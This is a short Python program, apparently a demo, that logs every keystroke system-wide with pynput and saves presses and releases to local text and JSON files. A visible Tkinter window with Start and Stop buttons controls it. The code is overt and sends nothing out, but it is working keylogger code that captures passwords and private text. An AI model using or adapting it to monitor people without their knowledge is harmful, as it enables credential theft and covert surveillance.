from pynput import keyboard
import json
import tkinter as tk
from tkinter import messagebox

key_list = []
current_entry = {}
formatted_lines = []
listener = None

def update_txt_file():
    with open("logs.txt", "w") as f:
        for line in formatted_lines:
            f.write(line + "\n")

def update_json_file():
    with open("logs.json", "w") as f:
        json.dump(formatted_lines, f, indent=4)

def on_press(key):
    global current_entry

    key = str(key).replace("'", "")

    if not current_entry:
        current_entry["Pressed"] = key
    else:
        current_entry["Held"] = key

def on_release(key):
    global current_entry, formatted_lines

    key = str(key).replace("'", "")
    current_entry["Released"] = key

    line_parts = []
    for k, v in current_entry.items():
        line_parts.append(f"{k} : {v}")

    formatted_line = " , ".join(line_parts)
    formatted_lines.append(formatted_line)

    update_txt_file()
    update_json_file()

    current_entry = {}

def start_logger():
    global listener, formatted_lines
    formatted_lines = []
    listener = keyboard.Listener(
        on_press=on_press,
        on_release=on_release
    )
    listener.start()
    messagebox.showinfo("Status", "Keystroke logging started")

def stop_logger():
    global listener
    if listener:
        listener.stop()
        listener = None
    messagebox.showinfo("Status", "Keystroke logging stopped")
    root.destroy()

root = tk.Tk()
root.title("Key Logger (Demo)")
root.geometry("300x200")

tk.Button(root, text="Start Logger", width=20, command=start_logger).pack(pady=20)
tk.Button(root, text="Stop Logger", width=20, command=stop_logger).pack(pady=10)

root.mainloop()